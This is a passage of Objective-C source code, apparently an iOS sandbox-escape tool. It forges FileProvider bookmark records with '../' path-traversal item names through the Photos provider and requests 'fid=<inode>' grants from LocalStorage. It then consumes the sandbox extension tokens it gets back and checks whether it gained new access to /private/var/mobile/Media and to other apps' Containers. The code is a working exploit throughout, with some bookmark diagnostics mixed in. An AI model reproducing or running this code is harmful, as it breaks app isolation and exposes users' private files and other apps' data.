/// inode sweep, so ask the parent directory before doing any expensive work.
static BOOL HDPathMayExist(NSString *path) {
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) return YES;
    NSString *parent = [path stringByDeletingLastPathComponent];
    if (!parent.length || [parent isEqualToString:path]) return YES;
    NSArray<NSString *> *entries =
        [[NSFileManager defaultManager] contentsOfDirectoryAtPath:parent error:nil];
    // If the parent cannot be listed, the path may still exist behind the
    // sandbox; let the lookup try instead of silently skipping a real root.
    if (entries.count == 0) return YES;
    return [entries containsObject:path.lastPathComponent];
}

/// Walk the inode range only until this exact path is found. The old sweep
/// always spent its full time budget (ten seconds) and kept every resolved
/// path in memory. This version allocates nothing per iteration, checks the
/// clock once per 8192 inodes, and stops on the first match.
static unsigned long long FindInodeForPath(NSString *path,
                                           unsigned long long maxInodes,
                                           double seconds) {
    NSNumber *cached = CachedInodeForPath(path);
    if (cached) return cached.unsignedLongLongValue;

    NSString *key = InoCacheKey(path);
    NSString *alternate = [key hasPrefix:@"/private/"]
        ? [key substringFromIndex:8]
        : [@"/private" stringByAppendingString:key];
    const char *want = key.fileSystemRepresentation;
    const char *alt = alternate.fileSystemRepresentation;
    if (!want) return 0;

    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0) return 0;
    fsid_t fsid = sfs.f_fsid;
    char buf[PATH_MAX];
    NSDate *started = [NSDate date];
    unsigned long long found = 0;

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if ((ino & 0x1FFFULL) == 0 && -[started timeIntervalSinceNow] > seconds) break;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        if (strcmp(buf, want) == 0 || (alt && strcmp(buf, alt) == 0)) {
            found = ino;
            break;
        }
    }
    if (found) StoreInodeForPath(path, found);
    L(@"inode lookup %@ -> %llu (%.2fs)", path, found, -[started timeIntervalSinceNow]);
    return found;
}

static unsigned long long ResolveInodeByWalk(NSString *path);

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
NSDictionary *hd_fid_grant(NSString *path) {
    if (!HDConnectionIsUsable()) {
        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            return @{ @"ok": @NO, @"path": path, @"stage": @"connect",
                      @"detail": connection[@"error"] ?: @"connect failed" };
        }
    }
    NSNumber *ino = CachedInodeForPath(path);
    if (!ino) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0) {
            ino = @(st.st_ino);
            StoreInodeForPath(path, st.st_ino);
        }
    }
    if (!ino && HDPathMayExist(path)) {
        unsigned long long walked = ResolveInodeByWalk(path);
        if (walked) ino = @(walked);
    }
    if (!ino) {
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"the path is absent or its inode could not be resolved in the time budget" };
    }
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };
}

/// Walk down from the deepest ancestor that lstat can see. This is O(depth)
/// and never probes hundreds of random inodes through XPC. If the directory
/// walk is blocked, fall back to one bounded, early-exit inode lookup.
static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSNumber *cached = CachedInodeForPath(path);
    if (cached) return cached.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    if (comps.count < 2) return 0;

    NSString *cur = @"/";
    unsigned long long ino = 0;
    NSUInteger idx = 1;
    for (NSUInteger i = 1; i < comps.count; i++) {
        NSString *next = [cur stringByAppendingPathComponent:comps[i]];
        struct stat st;
        if (lstat(next.fileSystemRepresentation, &st) != 0) break;
        cur = next;
        ino = st.st_ino;
        idx = i + 1;
    }
    if (idx >= comps.count) {
        StoreInodeForPath(path, ino);
        return ino;
    }
    if (!ino) return FindInodeForPath(path, 1200000, 2.0);

    for (NSUInteger i = idx; i < comps.count; i++) {
        NSString *want = comps[i];
        DIR *d = opendir(cur.fileSystemRepresentation);
        if (!d) return FindInodeForPath(path, 1200000, 2.0);
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) {
                next = e->d_ino;
                break;
            }
        }
        closedir(d);
        if (!next) return FindInodeForPath(path, 1200000, 2.0);
        ino = next;
        cur = [cur stringByAppendingPathComponent:want];
    }
    StoreInodeForPath(path, ino);
    return ino;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    int generation = 0;
    id<HDVoiceShortcuts> proxy = HDRetainProxyGeneration(&generation);
    if (!proxy || !HDConnectionIsUsable()) {
        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            return @{ @"label": label, @"state": @"timeout",
                      @"error": connection[@"error"] ?: @"connect failed" };
        }
        proxy = HDRetainProxyGeneration(&generation);
    }
    if (!proxy) return @{ @"label": label, @"state": @"timeout", @"error": @"no XPC proxy" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        HDMarkConnectionDeadForGeneration(generation);
        return @{ @"label": label, @"state": @"timeout" };
    }
    if (HDFatalXPCError(replyError)) HDMarkConnectionDeadForGeneration(generation);

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 4, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!HDConnectionIsUsable()) {
        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"error": connection[@"error"] ?: @"connect failed" };
        }
    }
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) return @{ @"ok": @NO, @"error": @"no carrier" };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    // Opening the requested path after consuming the token is the real proof
    // of access. The resolved URL can legitimately differ in spelling (for
    // example a firmlink or a symlink target), so requiring an exact string
    // match made the shim fall through to the much slower fid= route even
    // when the Photos grant had already succeeded. For a container directory,
    // opening its metadata plist is the stronger proof; a bare root directory
    // must still match the expected URL because listing a root does not prove
    // that its children were granted.
    BOOL opened = [result[@"afterOpenError"] intValue] == 0;
    NSString *metadata = [canonical stringByAppendingPathComponent:
        @".com.apple.mobile_container_manager.metadata.plist"];
    int metadataFD = open(metadata.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    BOOL metadataReadable = metadataFD >= 0;
    if (metadataFD >= 0) close(metadataFD);
    BOOL acceptable = [result[@"urlMatches"] boolValue] || metadataReadable;
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] && opened && acceptable);
    return result;
}


